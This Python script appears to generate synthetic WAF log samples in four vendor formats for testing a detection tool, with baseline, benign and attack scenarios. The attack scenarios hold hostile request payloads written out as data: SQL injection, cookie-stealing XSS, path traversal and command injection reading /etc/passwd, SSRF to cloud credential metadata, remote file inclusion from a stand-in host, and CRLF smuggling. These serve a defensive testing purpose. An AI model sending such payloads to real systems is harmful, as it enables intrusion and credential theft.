"""Deterministic synthetic WAF log generator covering all 12 scenarios (seed 57)."""

from __future__ import annotations

import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path

random.seed(57)
OUT = Path(__file__).resolve().parents[1] / "data" / "samples"
OUT.mkdir(parents=True, exist_ok=True)


def modsec(
    ts: datetime,
    ip: str,
    method: str,
    uri: str,
    host: str,
    status: int = 200,
    action: str = "allow",
    rule_id: str | None = None,
    rule_msg: str | None = None,
    body: str = "",
    ua: str = "Mozilla/5.0 Chrome/131",
) -> str:
    return json.dumps(
        {
            "source": "modsecurity",
            "record": {
                "transaction": {
                    "time_stamp": ts.isoformat(),
                    "client_ip": ip,
                    "action": action,
                    "request": {
                        "method": method,
                        "uri": uri,
                        "body": body,
                        "headers": {"Host": host, "User-Agent": ua},
                    },
                    "response": {"http_code": status},
                    "messages": (
                        [{"message": rule_msg or "", "details": {"ruleId": rule_id}}]
                        if rule_id
                        else []
                    ),
                }
            },
        }
    )


def aws_waf(
    ts: datetime,
    ip: str,
    method: str,
    uri: str,
    args: str,
    host: str,
    action: str = "ALLOW",
    status: int = 200,
    rule_id: str = "Default_Action",
    rule_msg: str | None = None,
    ua: str = "Mozilla/5.0 Chrome/131",
    body: str = "",
) -> str:
    return json.dumps(
        {
            "source": "aws_waf",
            "record": {
                "timestamp": int(ts.timestamp() * 1000),
                "action": action,
                "terminatingRuleId": rule_id,
                "rule_message": rule_msg,
                "httpSourceName": "ALB",
                "httpResponseCode": status,
                "body": body,
                "httpRequest": {
                    "clientIp": ip,
                    "httpMethod": method,
                    "uri": uri,
                    "args": args,
                    "headers": [
                        {"name": "Host", "value": host},
                        {"name": "User-Agent", "value": ua},
                    ],
                },
            },
        }
    )


def cloudflare(
    ts: datetime,
    ip: str,
    method: str,
    uri: str,
    host: str,
    status: int = 200,
    action: str = "allow",
    rule_id: str | None = None,
    desc: str | None = None,
    body: str = "",
    ua: str = "Mozilla/5.0 Firefox/133",
) -> str:
    return json.dumps(
        {
            "source": "cloudflare_waf",
            "record": {
                "Datetime": ts.isoformat(),
                "ClientIP": ip,
                "ClientRequestMethod": method,
                "ClientRequestURI": uri,
                "ClientRequestHost": host,
                "ClientRequestUserAgent": ua,
                "EdgeResponseStatus": status,
                "Action": action,
                "RuleID": rule_id,
                "Description": desc,
                "RequestBody": body,
            },
        }
    )


def proxy(
    ts: datetime,
    ip: str,
    method: str,
    uri: str,
    host: str,
    status: int = 200,
    action: str = "allow",
    rule_id: str | None = None,
    rule_msg: str | None = None,
    body: str = "",
    ua: str = "Mozilla/5.0 Safari/17",
    headers: dict[str, str] | None = None,
) -> str:
    return json.dumps(
        {
            "source": "generic_proxy",
            "record": {
                "timestamp": ts.isoformat(),
                "src_ip": ip,
                "method": method,
                "uri": uri,
                "host": host,
                "user_agent": ua,
                "status": status,
                "waf_action": action,
                "rule_id": rule_id,
                "rule_message": rule_msg,
                "body": body,
                "headers": headers or {},
            },
        }
    )


def baseline_lines() -> list[str]:
    start = datetime(2026, 12, 1, 9, 0, tzinfo=timezone.utc)
    lines: list[str] = []
    normal_ips = ["198.51.100.10", "198.51.100.11", "198.51.100.12", "198.51.100.13"]
    for hour in range(24):
        t = start + timedelta(hours=hour)
        ip = normal_ips[hour % len(normal_ips)]
        # Normal website browsing
        lines.append(modsec(t, ip, "GET", "/", "shop.corp.example", 200, "allow"))
        lines.append(
            cloudflare(t + timedelta(seconds=10), ip, "GET", "/products?cat=books", "shop.corp.example")
        )
        # Normal API requests with GET/POST/PUT
        lines.append(aws_waf(t + timedelta(seconds=20), ip, "GET", "/api/v1/orders", "limit=20", "api.corp.example"))
        lines.append(
            aws_waf(
                t + timedelta(seconds=30),
                ip,
                "POST",
                "/api/v1/orders",
                "",
                "api.corp.example",
                body='{"sku":"bk-10","qty":1}',
            )
        )
        lines.append(
            proxy(
                t + timedelta(seconds=40),
                ip,
                "PUT",
                "/api/v1/users/profile",
                "api.corp.example",
                body='{"theme":"dark"}',
            )
        )
    return lines


def attack_lines() -> list[str]:
    t0 = datetime(2026, 12, 15, 10, 0, tzinfo=timezone.utc)
    lines: list[str] = []

    # Scenario 3 & 10: WAF-blocked SQL Injection via ModSecurity
    lines.append(
        modsec(
            t0,
            "203.0.113.50",
            "GET",
            "/products?id=1' OR '1'='1--",
            "shop.corp.example",
            status=403,
            action="block",
            rule_id="942100",
            rule_msg="SQL Injection Attack Detected via libinjection",
        )
    )

    # Scenario 4: XSS via Cloudflare WAF (logged/allowed)
    lines.append(
        cloudflare(
            t0 + timedelta(minutes=2),
            "203.0.113.55",
            "POST",
            "/search",
            "shop.corp.example",
            status=200,
            action="log",
            rule_id="cf-xss-101",
            desc="XSS payload observed",
            body="q=<script>alert(document.cookie)</script>",
        )
    )

    # Scenario 5: Path Traversal via Generic Proxy
    lines.append(
        proxy(
            t0 + timedelta(minutes=4),
            "203.0.113.60",
            "GET",
            "/download?file=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
            "shop.corp.example",
            status=403,
            action="block",
            rule_id="930100",
            rule_msg="Path Traversal Attack (/../)",
        )
    )

    # Scenario 6: SSRF against cloud metadata endpoint via AWS WAF
    lines.append(
        aws_waf(
            t0 + timedelta(minutes=6),
            "203.0.113.65",
            "GET",
            "/api/v1/preview",
            "url=http://169.254.169.254/latest/meta-data/iam/security-credentials/",
            "api.corp.example",
            action="ALLOW",
            status=200,
            rule_id="Default_Action",
        )
    )

    # Scenario 7: Command Injection via ModSecurity
    lines.append(
        modsec(
            t0 + timedelta(minutes=8),
            "203.0.113.70",
            "POST",
            "/api/v1/tools/ping",
            "api.corp.example",
            status=200,
            action="allow",
            body="target=8.8.8.8; cat /etc/passwd",
        )
    )

    # Scenario 8: Repeated administrative endpoint probing (scanner)
    probe_paths = ["/.env", "/.git/config", "/wp-login.php", "/admin", "/actuator/env"]
    for i, path in enumerate(probe_paths):
        lines.append(
            proxy(
                t0 + timedelta(minutes=10, seconds=i * 5),
                "203.0.113.80",
                "GET",
                path,
                "shop.corp.example",
                status=404,
                action="allow",
                ua="Nuclei - Open-source project",
            )
        )

    # Scenario 9: API abuse (unexpected DELETE method + 22-request volume burst)
    lines.append(
        aws_waf(
            t0 + timedelta(minutes=12),
            "203.0.113.88",
            "DELETE",
            "/api/v1/users/profile",
            "",
            "api.corp.example",
            action="ALLOW",
            status=200,
        )
    )
    for i in range(21):
        lines.append(
            aws_waf(
                t0 + timedelta(minutes=12, seconds=i + 1),
                "203.0.113.88",
                "GET",
                "/api/v1/orders",
                f"offset={i * 100}",
                "api.corp.example",
                action="ALLOW",
                status=200,
            )
        )

    # Scenario 12: Multi-category attack campaign from one simulated source (198.51.100.77)
    camp_ip = "198.51.100.77"
    t_c = t0 + timedelta(minutes=20)
    for i, path in enumerate(["/.env", "/admin", "/.git/config", "/phpinfo.php", "/console"]):
        lines.append(
            proxy(
                t_c + timedelta(seconds=i * 4),
                camp_ip,
                "GET",
                path,
                "shop.corp.example",
                status=404,
                action="allow",
                ua="sqlmap/1.8",
            )
        )
    lines.append(
        modsec(
            t_c + timedelta(minutes=1),
            camp_ip,
            "GET",
            "/products?id=1 UNION SELECT username,password FROM users--",
            "shop.corp.example",
            status=403,
            action="block",
            rule_id="942190",
            rule_msg="UNION SELECT SQLi blocked",
        )
    )
    lines.append(
        cloudflare(
            t_c + timedelta(minutes=2),
            camp_ip,
            "GET",
            "/render?page=http://drop.untrusted.example/shell.txt",
            "shop.corp.example",
            status=200,
            action="log",
            rule_id="cf-rfi-202",
            desc="Remote file inclusion attempt",
        )
    )
    lines.append(
        proxy(
            t_c + timedelta(minutes=3),
            camp_ip,
            "POST",
            "/api/v1/echo%0d%0aSet-Cookie:evil=1",
            "shop.corp.example",
            status=400,
            action="block",
            rule_id="proto-921",
            rule_msg="CRLF injection / smuggling header",
            headers={"content-length": "10", "transfer-encoding": "chunked"},
        )
    )
    lines.append(
        modsec(
            t_c + timedelta(minutes=4),
            camp_ip,
            "POST",
            "/api/v1/tools/ping",
            "api.corp.example",
            status=200,
            action="allow",
            body="host=1.1.1.1 && id",
        )
    )
    return lines


def benign_lines() -> list[str]:
    t0 = datetime(2026, 12, 15, 9, 30, tzinfo=timezone.utc)
    return [
        # Scenario 1: Normal website browsing
        modsec(t0, "198.51.100.10", "GET", "/products", "shop.corp.example", 200, "allow"),
        # Scenario 2: Normal API requests with GET/POST/PUT
        aws_waf(t0 + timedelta(minutes=1), "198.51.100.11", "GET", "/api/v1/orders", "limit=10", "api.corp.example"),
        aws_waf(
            t0 + timedelta(minutes=2),
            "198.51.100.11",
            "POST",
            "/api/v1/orders",
            "",
            "api.corp.example",
            body='{"sku":"bk-42","qty":2}',
        ),
        proxy(
            t0 + timedelta(minutes=3),
            "198.51.100.12",
            "PUT",
            "/api/v1/users/profile",
            "api.corp.example",
            body='{"notifications":true}',
        ),
        # Scenario 11: Attack-like requests that are actually legitimate application traffic
        proxy(
            t0 + timedelta(minutes=5),
            "198.51.100.13",
            "GET",
            "/api/v1/orders?sort=desc&select=summary",
            "api.corp.example",
            200,
            "allow",
        ),
        modsec(
            t0 + timedelta(minutes=6),
            "198.51.100.13",
            "POST",
            "/api/v1/docs/render",
            "docs.corp.example",
            200,
            "allow",
            body='{"text":"Please select items from the union catalog and drop off at desk."}',
        ),
        cloudflare(
            t0 + timedelta(minutes=7),
            "198.51.100.12",
            "POST",
            "/api/v1/webhooks/callback?url=https://docs.corp.example/guide",
            "api.corp.example",
            200,
            "allow",
        ),
    ]


if __name__ == "__main__":
    for name, fn in (
        ("baseline.jsonl", baseline_lines),
        ("attack.jsonl", attack_lines),
        ("benign.jsonl", benign_lines),
    ):
        rows = fn()
        (OUT / name).write_text("\n".join(rows) + "\n", encoding="utf-8")
        print(f"{name}: {len(rows)} events")
